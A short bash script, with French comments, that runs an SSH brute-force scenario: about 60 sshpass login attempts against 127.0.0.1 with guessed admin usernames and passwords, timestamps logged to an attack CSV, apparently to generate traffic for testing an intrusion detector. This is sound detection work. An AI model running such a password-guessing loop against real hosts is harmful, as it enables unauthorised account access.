#!/bin/bash
# Scénario 1 : attaque par force brute sur SSH (environ 60 mots de passe essayés).
DEBUT=$(date -Is)
echo "Force brute lancée à $DEBUT"
for i in $(seq 1 60); do
  sshpass -p "motdepasse$i" ssh -o StrictHostKeyChecking=no -o PubkeyAuthentication=no \
    -o NumberOfPasswordPrompts=1 -o ConnectTimeout=5 "admin$((i % 5))@127.0.0.1" true > /dev/null 2>&1 &
  [ $((i % 6)) -eq 0 ] && wait
done
wait
FIN=$(date -Is)
echo "force_brute,$DEBUT,$FIN" >> /opt/ia/attaques.csv
echo "Force brute terminée à $FIN"
